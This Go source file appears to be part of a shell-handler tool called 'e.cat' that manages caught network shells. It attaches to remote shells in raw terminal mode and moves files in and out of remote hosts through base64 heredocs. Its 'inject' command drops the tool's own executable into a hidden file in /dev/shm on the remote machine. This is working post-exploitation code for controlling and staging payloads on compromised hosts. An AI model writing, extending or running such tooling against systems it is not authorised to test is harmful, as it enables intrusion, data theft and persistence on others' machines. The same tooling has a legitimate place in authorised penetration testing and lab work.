package main

import (
	"encoding/base64"
	"fmt"
	"io"
	"net"
	"os"
	"os/exec"
	"os/signal"
	"path/filepath"
	"strings"
	"syscall"
	"time"
)

func makeRaw() (restore func(), err error) {
	noop := func() {}
	cmd := exec.Command("stty", "-g")
	cmd.Stdin = os.Stdin
	out, err := cmd.Output()
	if err != nil {
		return noop, err
	}
	saved := strings.TrimSpace(string(out))
	set := exec.Command("stty", "raw", "-echo", "-ixon")
	set.Stdin = os.Stdin
	if err := set.Run(); err != nil {
		return noop, err
	}
	return func() {
		r := exec.Command("stty", saved)
		r.Stdin = os.Stdin
		r.Run()
	}, nil
}

func attachConn(conn net.Conn, shellID int, execMode bool, outFile *os.File) {
	restore, err := makeRaw()
	if err != nil {
		io.Copy(os.Stdout, conn)
		return
	}
	defer restore()

	fd := int(os.Stdin.Fd())
	syscall.SetNonblock(fd, true)
	defer syscall.SetNonblock(fd, false)

	var s *netShell
	if shellID > 0 {
		s = findShell(shellID)
	}
	shown := 0
	emit := func() {
		if s == nil {
			return
		}
		str := s.buf.String()
		if len(str) <= shown {
			return
		}
		chunk := strings.ReplaceAll(str[shown:], "\r\n", "\n")
		chunk = strings.ReplaceAll(chunk, "\n", "\r\n")
		fmt.Print(chunk)
		shown = len(str)
	}
	if s != nil {
		fmt.Printf("\r\n%sattached sh%d; detach Ctrl+C%s\r\n", cDim, s.id, cReset)
	}
	emit()

	detached := false
	interactive := false
	buf := make([]byte, 32*1024)
	for {
		if n, _ := syscall.Read(fd, buf); n > 0 {
			for i := 0; i < n; i++ {
				if buf[i] == detachKey {
					detached = true
					continue
				}
				if buf[i] == interactiveKey {
					interactive = true
					break
				}
				conn.Write(buf[i : i+1])
			}
		}
		if interactive {
			interactive = false
			interactivePrompt(s, conn, execMode)
			restoreRaw()
			conn.SetReadDeadline(time.Time{})
			syscall.SetNonblock(fd, true)
		}
		if execMode || s == nil {
			conn.SetReadDeadline(time.Now().Add(20 * time.Millisecond))
			n, rerr := conn.Read(buf)
			if n > 0 {
				writeNorm(buf[:n], outFile)
			} else if rerr != nil {
				if ne, ok := rerr.(net.Error); ok && ne.Timeout() {
					// idle: loop back to poll stdin
				} else {
					break
				}
			}
		} else {
			emit()
			if !s.running() {
				emit()
				break
			}
		}
		if detached {
			break
		}
		time.Sleep(20 * time.Millisecond)
	}
	if s != nil && !s.running() {
		info("shell sh%d closed.", s.id)
	} else if detached {
		if s != nil {
			info("detached; sh%d keeps running.", s.id)
		} else {
			info("detached.")
		}
	}
}

const interactiveKey = 0x1d

// writeNorm writes p to stdout converting bare \n to \r\n so a raw terminal
// does not staircase, and mirrors the raw bytes to outFile.
func writeNorm(p []byte, outFile *os.File) {
	out := make([]byte, 0, len(p)+8)
	for i := 0; i < len(p); i++ {
		c := p[i]
		if c == '\n' && (i == 0 || p[i-1] != '\r') {
			out = append(out, '\r')
		}
		out = append(out, c)
	}
	os.Stdout.Write(out)
	if outFile != nil {
		outFile.Write(p)
	}
}

func restoreRaw() {
	set := exec.Command("stty", "raw", "-echo", "-ixon")
	set.Stdin = os.Stdin
	set.Run()
}

func interactivePrompt(s *netShell, conn net.Conn, execMode bool) {
	// stay in raw mode and do our own line editing so Ctrl+] (0x1d) is
	// detected immediately instead of waiting for Enter in cooked mode.
	syscall.SetNonblock(int(os.Stdin.Fd()), false)
	signal.Ignore(os.Interrupt)
	defer signal.Reset(os.Interrupt)

	fmt.Printf("\r\n%s── e.cat interactive  (Ctrl+] resumes session) ──%s\r\n", cCyan, cReset)
	fmt.Printf("%scommands: !<cmd> | inject | upload <local> [remote] | download <remote> [local] | help | exit%s\r\n", cDim, cReset)
	fd := int(os.Stdin.Fd())
	for {
		fmt.Printf("%se.cat>%s ", cCyan, cReset)
		line, resume := readCmdLine(fd)
		if resume {
			fmt.Printf("\r\n")
			return
		}
		if strings.HasPrefix(strings.TrimSpace(line), "!") {
			runLocal(strings.TrimSpace(line)[1:])
			continue
		}
		parts := parseCmd(strings.TrimSpace(line))
		if len(parts) == 0 {
			continue
		}
		switch parts[0] {
		case "exit", "quit", "back":
			fmt.Println()
			return
		case "help":
			fmt.Printf("%scommands:%s\n", cBold, cReset)
			fmt.Printf("  !<cmd>                       run a system command on YOUR machine\n")
			fmt.Printf("  inject                       load e.cat into remote RAM (/dev/shm)\n")
			fmt.Printf("  upload <local> [remote]      send local file -> remote (default /tmp/<name>)\n")
			fmt.Printf("  download <remote> [local]    fetch remote file -> local (default ./<name>)\n")
			fmt.Printf("  exit                         back to shell (Ctrl+] also resumes)\n")
		case "inject":
			interactiveInject(s, conn, execMode)
		case "upload":
			interactiveUpload(s, conn, execMode, parts[1:])
		case "download":
			interactiveDownload(s, conn, execMode, parts[1:])
		default:
			warn("unknown command: %s (try: help)", parts[0])
		}
	}
}

// runLocal executes a command on the local machine with a cooked terminal so
// interactive programs behave, then restores raw mode for the prompt.
func runLocal(cmd string) {
	cmd = strings.TrimSpace(cmd)
	if cmd == "" {
		return
	}
	cooked := exec.Command("stty", "sane")
	cooked.Stdin = os.Stdin
	cooked.Run()
	c := exec.Command("sh", "-c", cmd)
	c.Stdin = os.Stdin
	c.Stdout = os.Stdout
	c.Stderr = os.Stdout
	c.Run()
	restoreRaw()
}

// readCmdLine reads one line from fd in raw mode with manual echo. It returns
// resume=true when Ctrl+] (0x1d) is pressed, so the caller can jump back to
// the session without pressing Enter.
func readCmdLine(fd int) (string, bool) {
	var out []byte
	b := make([]byte, 1)
	for {
		n, err := syscall.Read(fd, b)
		if n <= 0 || err != nil {
			if err == syscall.EINTR {
				continue
			}
			return string(out), false
		}
		c := b[0]
		switch {
		case c == 0x1d: // Ctrl+] -> resume
			return string(out), true
		case c == '\r' || c == '\n':
			fmt.Print("\r\n")
			return string(out), false
		case c == 0x7f || c == 0x08: // backspace
			if len(out) > 0 {
				out = out[:len(out)-1]
				fmt.Print("\b \b")
			}
		case c == 0x03: // Ctrl+C ignored at prompt
		case c >= 0x20:
			out = append(out, c)
			fmt.Printf("%c", c)
		}
	}
}

func remoteWrite(s *netShell, conn net.Conn, b string) error {
	if s != nil {
		s.mu.Lock()
		_, err := s.conn.Write([]byte(b))
		s.mu.Unlock()
		return err
	}
	_, err := conn.Write([]byte(b))
	return err
}

func normalize(b []byte) string {
	return strings.ReplaceAll(strings.ReplaceAll(string(b), "\r\n", "\n"), "\r", "\n")
}

func randToken() string {
	return fmt.Sprintf("%x", time.Now().UnixNano())
}

// waitMarker waits until token appears in the remote output and returns all
// accumulated normalized output seen so far. onProgress, if non-nil, is called
// with the number of accumulated bytes as they arrive.
func waitMarker(s *netShell, conn net.Conn, token string, timeout time.Duration, onProgress func(int)) (string, bool) {
	deadline := time.Now().Add(timeout)
	needle := "\n" + token + "\n"
	if s == nil {
		acc := make([]byte, 0, 4096)
		buf := make([]byte, 32*1024)
		for time.Now().Before(deadline) {
			conn.SetReadDeadline(time.Now().Add(200 * time.Millisecond))
			n, err := conn.Read(buf)
			if n > 0 {
				acc = append(acc, buf[:n]...)
				if onProgress != nil {
					onProgress(len(acc))
				}
				if strings.Contains(normalize(acc), needle) {
					return normalize(acc), true
				}
			}
			if err != nil {
				if ne, ok := err.(net.Error); ok && ne.Timeout() {
					continue
				}
				return normalize(acc), strings.Contains(normalize(acc), needle)
			}
		}
		return normalize(acc), strings.Contains(normalize(acc), needle)
	}
	for time.Now().Before(deadline) {
		txt := normalize([]byte(s.buf.String()))
		if onProgress != nil {
			onProgress(len(txt))
		}
		if strings.Contains(txt, needle) {
			return txt, true
		}
		time.Sleep(50 * time.Millisecond)
	}
	txt := normalize([]byte(s.buf.String()))
	return txt, strings.Contains(txt, needle)
}

func human(n int64) string {
	const unit = 1024
	if n < unit {
		return fmt.Sprintf("%dB", n)
	}
	div, exp := int64(unit), 0
	for m := n / unit; m >= unit; m /= unit {
		div *= unit
		exp++
	}
	return fmt.Sprintf("%.1f%cB", float64(n)/float64(div), "KMGTPE"[exp])
}

func printProgress(off, total int64, label string) {
	if total <= 0 {
		return
	}
	pct := int(off * 100 / total)
	if pct < 0 {
		pct = 0
	}
	if pct > 100 {
		pct = 100
	}
	fmt.Printf("\r%s: %d%% (%s/%s)", label, pct, human(off), human(total))
}

func interactiveInject(s *netShell, conn net.Conn, execMode bool) {
	exe, err := os.Executable()
	if err != nil {
		errp("inject: %v", err)
		return
	}
	data, err := os.ReadFile(exe)
	if err != nil {
		errp("inject: %v", err)
		return
	}

	b64 := base64.StdEncoding.EncodeToString(data)
	const line = 120
	remote := "/dev/shm/.e.cat"
	token := randToken()
	done := "DONE_" + token
	total := int64(len(b64))
	var sent int64

	go func() {
		remoteWrite(s, conn, "rm -f "+remote+"\n")
		// Use heredoc for portable base64 decode
		remoteWrite(s, conn, "cat > '"+remote+".b64' << 'ECAT_EOF'\n")
		for i := 0; i < len(b64); i += line {
			end := i + line
			if end > len(b64) {
				end = len(b64)
			}
			remoteWrite(s, conn, b64[i:end]+"\n")
			sent = int64(end)
			printProgress(sent, total, "inject")
		}
		remoteWrite(s, conn, "ECAT_EOF\n")
		remoteWrite(s, conn, "base64 -d < '"+remote+".b64' > '"+remote+"' && rm -f '"+remote+".b64' && chmod +x '"+remote+"'\n")
		remoteWrite(s, conn, "echo "+done+"\n")
	}()
	if _, ok := waitMarker(s, conn, done, 300*time.Second, nil); ok {
		fmt.Println()
		info("inject: e.cat loaded into RAM at %s", remote)
	} else {
		fmt.Println()
		warn("inject: timed out waiting for remote")
	}
}

func interactiveUpload(s *netShell, conn net.Conn, execMode bool, args []string) {
	if len(args) < 1 {
		warn("usage: upload <local> [remote]")
		return
	}
	local := args[0]
	remote := "/tmp/" + filepath.Base(local)
	if len(args) >= 2 {
		remote = args[1]
	}
	data, err := os.ReadFile(local)
	if err != nil {
		errp("upload: %v", err)
		return
	}
	b64 := base64.StdEncoding.EncodeToString(data)
	token := randToken()
	done := "DONE_" + token

	go func() {
		// Use heredoc for portable base64 decode (works in bash, fish, zsh, sh)
		remoteWrite(s, conn, "cat > '"+remote+".b64' << 'ECAT_EOF'\n")
		const line = 120
		total := int64(len(data))
		var sent int64
		if len(b64) == 0 {
			printProgress(0, 0, "upload")
		}
		for i := 0; i < len(b64); i += line {
			end := i + line
			if end > len(b64) {
				end = len(b64)
			}
			remoteWrite(s, conn, b64[i:end]+"\n")
			sent = int64(end) * 3 / 4
			if sent > total {
				sent = total
			}
			printProgress(sent, total, "upload")
		}
		remoteWrite(s, conn, "ECAT_EOF\n")
		remoteWrite(s, conn, "base64 -d < '"+remote+".b64' > '"+remote+"' && rm -f '"+remote+".b64'\n")
		remoteWrite(s, conn, "echo "+done+"\n")
	}()
	if _, ok := waitMarker(s, conn, done, 120*time.Second, nil); ok {
		info("upload: %s -> %s (%d bytes)", local, remote, len(data))
	} else {
		warn("upload: timed out waiting for remote")
	}
}

func interactiveDownload(s *netShell, conn net.Conn, execMode bool, args []string) {
	if len(args) < 1 {
		warn("usage: download <remote> [local]")
		return
	}
	remote := args[0]
	local := filepath.Base(remote)
	if len(args) >= 2 {
		local = args[1]
	}
	token := randToken()
	start := "START_" + token
	end := "END_" + token

	// Portable: base64 outputs to stdout, capture between markers
	if err := remoteWrite(s, conn, "echo "+start+" && base64 '"+remote+"' && echo "+end+"\n"); err != nil {
		errp("download: %v", err)
		return
	}
	prog := func(n int) {
		fmt.Printf("\rdownload: %s received", human(int64(n)*3/4))
	}
	txt, ok := waitMarker(s, conn, end, 120*time.Second, prog)
	fmt.Println()
	if !ok {
		warn("download: timed out waiting for remote")
		return
	}
	si := strings.Index(txt, "\n"+start+"\n")
	ei := strings.Index(txt, "\n"+end)
	if si < 0 || ei < 0 || ei <= si {
		warn("download: markers not found")
		return
	}
	payload := txt[si+len(start)+2 : ei]
	payload = strings.Join(strings.Fields(payload), "")
	raw, err := base64.StdEncoding.DecodeString(payload)
	if err != nil {
		errp("download: decode: %v", err)
		return
	}
	if err := os.WriteFile(local, raw, 0644); err != nil {
		errp("download: %v", err)
		return
	}
	info("download: %s -> %s (%d bytes)", remote, local, len(raw))
}

func cmdShellAttach(id int) {
	s := findShell(id)
	if s == nil {
		warn("no such shell: sh%d", id)
		return
	}
	if !s.running() {
		fmt.Print(s.buf.String())
		info("shell sh%d already closed.", id)
		return
	}
	attachConn(s.conn, id, s.execMode, nil)
}
